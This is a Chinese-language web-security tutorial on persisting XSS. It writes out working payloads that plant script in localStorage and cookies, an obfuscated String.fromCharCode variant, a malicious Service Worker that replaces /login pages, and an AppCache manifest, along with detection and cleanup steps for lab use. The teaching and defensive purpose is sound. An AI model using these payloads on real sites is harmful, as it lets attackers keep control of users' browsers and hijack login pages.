XSS 持久化
========================================

本节导学
----------------------------------------
- 学完能做到：在拿到一次 XSS 后，把执行能力从"当前这次响应"延伸到"用户以后每次访问"，并能在浏览器里定位、验证、清除自己留下的持久化点。
- 前置知识：``document.cookie`` 与 ``localStorage`` 的读写（见 ``xss/source``）、Service Worker 的基本概念（见 ``vuln/clientside``）。
- 在真实工作中的位置：持久化决定一次 XSS 是"一次性弹窗"还是"长期控制"。红队演练里它用来维持入口，蓝队排查里它用来解释"为什么清掉注入点后 payload 还在跑"。

原理
----------------------------------------
普通 XSS 的 payload 活在服务器返回的那段 HTML 里，页面一关就没了。
持久化 XSS 换了个存放位置：把 payload 写进浏览器自己的存储或注册状态，让它下次被页面主动读出来。

类比：发传单有两种做法。站在路口见人就给（反射型），人走了就没了；把传单塞进每户的信箱（持久化），住户下次开信箱还会看到，而且不用你再跑一趟。

因果链：
1. 站点会把某些值存在本地，并在页面加载时读回来渲染。
2. 这份读取通常没有过滤，因为"这是自己写进去的数据"。
3. 一次 XSS 把 payload 写进该位置（Cookie、localStorage、Service Worker 缓存）。
4. 之后每次访问，页面主动把 payload 读出来塞进 HTML 或 ``eval``，注入点在服务端早已修好也不影响执行。

一句话判据：能写、能被回读、回读处不过滤，三点齐备才构成持久化。

分类与判断
----------------------------------------
按存放位置分四类，判据是"清除时要在哪里删"：

- 基于存储：Cookie、localStorage、sessionStorage、IndexedDB。判据是该值在 DevTools 的 Application 面板里可见，且清 Cookie 或清站点数据后 payload 消失。
- Service Worker：注册在源下，能拦截该作用域内所有请求。判据是 ``chrome://inspect/#service-workers`` 里存在可疑脚本，且断网后仍能打开被劫持的页面。
- AppCache / Cache Storage：把响应写进缓存，页面从缓存加载。判据是清除缓存后行为恢复。
- 网络侧持久化：可控网络环境下用中间人注入并缓存，属于前置条件更强的变种。

按可控性分两类：写入点是你现在这处 XSS（可控），或写入点是同域其它子站（需要先拿下子域）。

前置知识速查
----------------------------------------
Cookie 的读写。``document.cookie`` 只能读非 ``HttpOnly`` 的项，写入是覆盖式追加：

::

    document.cookie = 'theme=' + encodeURIComponent('dark') + '; path=/';
    document.cookie            // 应看到 theme=dark; 其他项

localStorage 的读写。同源共享，容量约 5MB，不会随请求发送：

::

    localStorage.setItem('nickname', 'PAYLOAD');
    localStorage.getItem('nickname');   // 应看到 PAYLOAD

Service Worker 注册。必须同源、HTTPS 或 localhost，作用域默认是脚本所在目录：

::

    navigator.serviceWorker.register('/sw.js', {scope: '/'});

排查入口。Chrome 的三个位置：Application 面板看存储与 SW，``chrome://inspect/#service-workers`` 看运行中的 SW，Application 的 Cache Storage 看缓存内容。

环境准备
----------------------------------------
起一个能把输入写进本地存储的靶场，用 DVWA 的存储型 XSS 或自建页面都行：

::

    docker run -d --name xss-lab -p PORT:80 vulnerables/web-dvwa

浏览器用一份独立的配置文件启动，避免污染日常环境，并打开开发者工具的 Application 面板。

分步实操
----------------------------------------
Step 1：找可写且会被回读的位置
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先用一次临时 payload，确认站点有没有"存下来再读回来"的路径。

::

    <script>localStorage.setItem('probe','zzq123')</script>
    应看到：执行后 Application → Local Storage 里出现 probe = zzq123

怎么判读：换成刷新页面，若页面上出现 ``zzq123``，说明存在回读点，且回读处没有过滤，这条路可用。只在存储里出现、页面不显示，说明回读没走这个键。

Step 2：把 payload 写进存储
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用同一个写入点，把可执行内容塞进去。

::

    <script>localStorage.setItem('nickname','<img src=x onerror=alert(document.domain)>')</script>
    刷新页面
    应看到：页面渲染昵称时弹窗；若只显示成文本，说明回读处做了编码

怎么判读：回读处若用 ``textContent`` 或模板默认转义，这条路不通，转 Cookie 版本或换别的键。若回读处把值塞进 ``innerHTML``，即成立。

Step 3：特殊字符被拦时换构造方式
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：写入点对引号或尖括号有过滤时，不传字面量，改成运行时拼接。

::

    <script>localStorage.setItem('nickname',String.fromCharCode(60,105,109,103,32,115,114,99,61,120,32,111,110,101,114,114,111,114,61,97,108,101,114,116,40,49,41,62))</script>
    应看到：存储里的值是一串数字拼出来的 <img src=x onerror=alert(1)>，回读时正常执行

怎么判读：``String.fromCharCode`` 只解决"字面量被过滤"，不解决"回读处编码"。两边都要看。

Step 4：用 Cookie 做持久化
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：站点把偏好、来源、主题存在 Cookie 并回显时，改用 Cookie 写入。

::

    <script>document.cookie='theme='+encodeURIComponent('<svg onload=alert(1)>')+'; path=/'</script>
    应看到：请求头里带 theme=...，回显主题的位置触发执行

怎么判读：DevTools 里该 Cookie 不带 ``HttpOnly`` 才可写；带 ``HttpOnly`` 时脚本写不进去，只剩服务端回显这条路。

Step 5：注册 Service Worker 拦截请求
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：能上传或能写入一个 JS 文件时，注册 SW 把作用域内的请求改成返回攻击者内容。

::

    // 恶意脚本，注册在 /sw.js
    self.addEventListener('fetch', function(e){
      if (e.request.url.indexOf('/login') > -1) {
        e.respondWith(new Response('<script>alert(1)</script>', {headers:{'Content-Type':'text/html'}}));
      }
    });

    // 触发注册
    <script>navigator.serviceWorker.register('/sw.js',{scope:'/'})</script>
    应看到：chrome://inspect/#service-workers 里出现该 SW；之后访问 /login 时页面被替换

怎么判读：注册要求同源且 HTTPS（localhost 例外）。作用域越宽影响越大，``scope:'/'`` 会接管全站。用户清站点数据或 SW 更新失败才会解除。

Step 6：确认与清除
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：把自己留下的痕迹列清楚，演练结束后逐项清掉。

::

    清除顺序：Application → Service Workers → Unregister
              Application → Storage → Clear site data
              chrome://serviceworker-internals 里确认已注销
    应看到：刷新页面后 payload 不再执行，Network 面板请求不再由 SW 接管

怎么判读：只删 localStorage 而 SW 还活着时，SW 可能重新写入；清除要按作用域从大到小做。

Step 7：网络侧持久化（AppCache 思路）
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：在可控网络环境下，用缓存机制把 payload 固化在客户端。

::

    <html manifest="cache.appcache">
    CACHE MANIFEST
    /login.html
    /payload.js

    应看到：首次访问后该页面从缓存加载，断网仍可打开并执行 payload

怎么判读：AppCache 已被现代浏览器移除，但同一思路在 Cache Storage 与 SW 上仍然成立，排查时要看 Cache Storage 而不是只查 AppCache。

验证与判读
----------------------------------------
成功判据三条：payload 在存储或 SW 里可见；关掉注入页面、重新访问仍执行；清除对应存储后不再执行。

失败时先查三件事：写入是否真的成功（看 Application 面板，不看页面表现）；回读处是否编码（对比存储值与运行时 DOM）；作用域与路径是否匹配（``path`` 不匹配的 Cookie、``scope`` 不覆盖的 SW 都不会生效）。

常见坑
----------------------------------------
- 只在当前页面验证。持久化要"关掉页面重进"才算成立。
- 忽略 ``HttpOnly``。Cookie 带这个属性时脚本写不进去，只能靠服务端回显。
- SW 注册失败却不看原因。常见是 HTTPS 缺失、脚本 Content-Type 不对、路径不在作用域内。
- 清除只做一半。删了存储没注销 SW，下次访问又被写回去。
- 把 AppCache 当成唯一路径。现代浏览器已移除，除非目标环境是老浏览器，否则优先用 SW 与 Cache Storage。

练习
----------------------------------------
1. 在本地页面把同一个 payload 分别写进 Cookie 与 localStorage，比较两种存放位置的回读时机差异。
2. 写一个只拦 ``/login`` 的 SW，验证它对其它路径没有影响，并说明作用域怎么写。
3. 给一个回读处做了 HTML 实体编码的站点，设计一条不需要尖括号的持久化链（提示：``String.fromCharCode`` 与回读处的属性落点）。
4. 综合题：目标对回读值做了转义、但把该值同时塞进了 ``<a href>``。设计一条持久化 payload，并说明为什么它不依赖 HTML 标签。

小结
----------------------------------------
持久化 = 写进浏览器 + 页面主动回读 + 回读处不过滤；判类看存放位置，清除按作用域从大到小做。

参考链接
----------------------------------------
- `Using Appcache and ServiceWorker for Evil <https://sakurity.com/blog/2015/08/13/middlekit.html>`_
- `Service Worker 安全探索 <https://github.com/etherdream/sw-sec>`_
- `MDN: Service Worker API <https://developer.mozilla.org/en-US/docs/Web/API/Service_Worker_API>`_